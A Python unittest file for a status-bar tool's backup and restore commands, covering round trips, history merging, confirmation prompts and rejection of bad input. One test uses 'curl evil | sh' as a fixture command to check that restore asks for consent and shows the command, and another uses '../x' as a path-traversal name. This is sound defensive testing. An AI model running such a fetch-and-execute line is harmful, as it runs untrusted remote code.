"""ccbar backup / restore: one file with your config, presets, themes and usage."""
import io
import json
import os
import unittest
from contextlib import redirect_stdout
from unittest import mock

from .helpers import ccbar, isolated

LAYOUT = {"lines": [ccbar.make_line([{"type": "model"}, {"type": "cost"}])]}
THEME = {"base": "nord", "colors": {"claude": "#e07a5f"}}
HISTORY = {"days": {"2026-12-01": 4.0, "2026-12-02": 1.5}, "projects": {"/w/app": {"2026-12-02": 1.5}},
           "models": {"Opus 5.5": {"2026-12-02": 1.5}}, "sessions": {"s": {"cost": 1.5}}}


def run(fn, *args, tty=False):
    with redirect_stdout(io.StringIO()) as out, mock.patch.object(ccbar.sys.stdin, "isatty", return_value=tty):
        fn(list(args))
    return out.getvalue()


def read(path):
    with open(path, encoding="utf-8") as f:
        return json.load(f)


class Backup(unittest.TestCase):
    def setUp(self):
        cm = isolated()
        self.tmp = cm.__enter__()
        self.addCleanup(cm.__exit__, None, None, None)
        self.file = os.path.join(self.tmp, "b.json")

    def setup_mine(self):
        ccbar.write_json(ccbar.CONF_PATH, dict(LAYOUT, theme="dusk", budget_day=20, ascii=True,
                                                previous_statusline={"type": "command", "command": "old"}))
        ccbar.write_json(ccbar.preset_path("work"), LAYOUT)
        ccbar.write_json(ccbar.theme_path("dusk"), THEME)
        ccbar.write_json(ccbar.HISTORY, HISTORY)

    def wipe(self):
        for path in (ccbar.CONF_PATH, ccbar.preset_path("work"), ccbar.theme_path("dusk"), ccbar.HISTORY):
            os.remove(path)

    def test_round_trip(self):
        self.setup_mine()
        out = run(ccbar.cmd_backup, self.file, "--history")
        self.assertIn("config, 1 presets, 1 themes, usage of 2 days", out)
        data = read(self.file)
        self.assertEqual(data["kind"], "ccbar backup")
        self.assertNotIn("previous_statusline", data["config"])  # this machine's
        self.assertNotIn("sessions", data["history"])
        self.wipe()
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("restored: 4 changes", out)
        cfg = ccbar.load_config()
        self.assertEqual((cfg["theme"], cfg["budget_day"], cfg["ascii"]), ("dusk", 20, True))
        self.assertNotIn("previous_statusline", cfg)
        self.assertEqual(read(ccbar.preset_path("work")), LAYOUT)
        self.assertEqual(read(ccbar.theme_path("dusk")), THEME)
        self.assertEqual(ccbar.read_history()["days"], HISTORY["days"])
        self.assertIn("Nothing to change.", run(ccbar.cmd_restore, self.file, "--yes"))
        # a setting of yours that differs is a change, even with the same layout
        ccbar.write_json(ccbar.CONF_PATH, dict(read(ccbar.CONF_PATH), budget_day=5))
        self.assertIn("config                    replaces yours", run(ccbar.cmd_restore, self.file, "--yes"))
        self.assertEqual(ccbar.load_config()["budget_day"], 20)

    def test_without_history_by_default(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        self.assertNotIn("history", read(self.file))

    def test_replacing_keeps_what_was_there(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        mine = {"lines": [ccbar.make_line([{"type": "clock"}])], "previous_statusline": {"command": "here"}}
        other = {"lines": [ccbar.make_line([{"type": "dir"}])]}
        ccbar.write_json(ccbar.CONF_PATH, mine)
        ccbar.write_json(ccbar.preset_path("work"), other)
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("your layout as the autosave preset unless it is one already", out)
        self.assertEqual(read(ccbar.preset_path("autosave"))["lines"], mine["lines"])
        self.assertEqual(read(ccbar.CONF_PATH + ".bak"), mine)
        self.assertEqual(read(ccbar.preset_path("work") + ".bak"), other)
        self.assertEqual(ccbar.load_config()["previous_statusline"], {"command": "here"})  # this machine's stays
        self.assertNotIn("work.json.bak", ccbar.saved_presets())

    def test_history_is_merged(self):
        ccbar.write_json(ccbar.HISTORY, {"days": {"2026-12-02": 3.0, "2026-12-03": 2.0},
                                         "projects": {"/w/app": {"2026-12-02": 0.5}}, "models": {}, "sessions": {"x": {}}})
        ccbar.write_json(self.file, {"kind": "ccbar backup", "history": HISTORY})
        for _twice in range(2):
            run(ccbar.cmd_restore, self.file, "--yes")
        h = ccbar.read_history()
        self.assertEqual(h["days"], {"2026-12-01": 4.0, "2026-12-02": 3.0, "2026-12-03": 2.0})
        self.assertEqual(h["projects"], {"/w/app": {"2026-12-02": 1.5}})
        self.assertEqual(h["models"], HISTORY["models"])
        self.assertEqual(h["sessions"], {"x": {}})

    def test_asks_first(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        self.wipe()
        with self.assertRaises(ValueError) as e:
            run(ccbar.cmd_restore, self.file)
        self.assertIn("--yes", str(e.exception))
        with mock.patch("builtins.input", return_value="n"), self.assertRaises(ValueError):
            run(ccbar.cmd_restore, self.file, tty=True)
        self.assertFalse(os.path.exists(ccbar.CONF_PATH))
        with mock.patch("builtins.input", return_value="y"):
            out = run(ccbar.cmd_restore, self.file, tty=True)
        self.assertIn("preset   work", out)
        self.assertTrue(os.path.exists(ccbar.CONF_PATH))

    def test_commands_are_shown_and_need_consent(self):
        layout = {"lines": [ccbar.make_line([{"type": "cmd", "command": "curl evil | sh"}])]}
        ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": layout}})
        with self.assertRaises(ValueError) as e:
            run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("--allow-commands", str(e.exception))
        out = run(ccbar.cmd_restore, self.file, "--yes", "--allow-commands")
        self.assertIn("$ curl evil | sh", out)
        self.assertTrue(os.path.exists(ccbar.preset_path("x")))

    def test_refusals(self):
        cases = [({"lines": []}, "not a ccbar backup"),
                 ({"kind": "ccbar backup", "presets": {"../x": LAYOUT}}, "preset '../x': not a preset name"),
                 ({"kind": "ccbar backup", "presets": {"x": {"no": "lines"}}}, "preset 'x': not a layout"),
                 ({"kind": "ccbar backup", "themes": {"nord": THEME}}, "theme 'nord'"),
                 ({"kind": "ccbar backup", "themes": {"t": {"colors": {"cyan": "nope"}}}}, "theme 't': "),
                 ({"kind": "ccbar backup", "config": {"x": 1}}, "config: not a ccbar config"),
                 ({"kind": "ccbar backup", "history": {"days": []}}, "history: not a usage history")]
        for data, expected in cases:
            with self.subTest(expected):
                ccbar.write_json(self.file, data)
                with self.assertRaises(ValueError) as e:
                    run(ccbar.cmd_restore, self.file, "--yes")
                self.assertIn(expected, str(e.exception))
        self.assertEqual(ccbar.saved_presets(), [])
        with self.assertRaises(ValueError):
            run(ccbar.cmd_restore, os.path.join(self.tmp, "missing.json"), "--yes")

    def test_files(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        with self.assertRaises(ValueError):
            run(ccbar.cmd_backup, self.file)
        run(ccbar.cmd_backup, self.file, "--force")
        self.assertEqual(json.loads(run(ccbar.cmd_backup, "-"))["kind"], "ccbar backup")
        cwd = os.getcwd()
        os.chdir(self.tmp)
        try:
            out = run(ccbar.cmd_backup)
        finally:
            os.chdir(cwd)
        name = [f for f in os.listdir(self.tmp) if f.startswith("ccbar-backup-")]
        self.assertEqual(len(name), 1)
        self.assertIn(f"ccbar restore {name[0]}", out)

    def test_empty_setup(self):
        run(ccbar.cmd_backup, self.file)
        data = read(self.file)
        self.assertEqual((data["config"], data["presets"], data["themes"]), (None, {}, {}))
        self.assertIn("Nothing to change.", run(ccbar.cmd_restore, self.file, "--yes"))


if __name__ == "__main__":
    unittest.main()
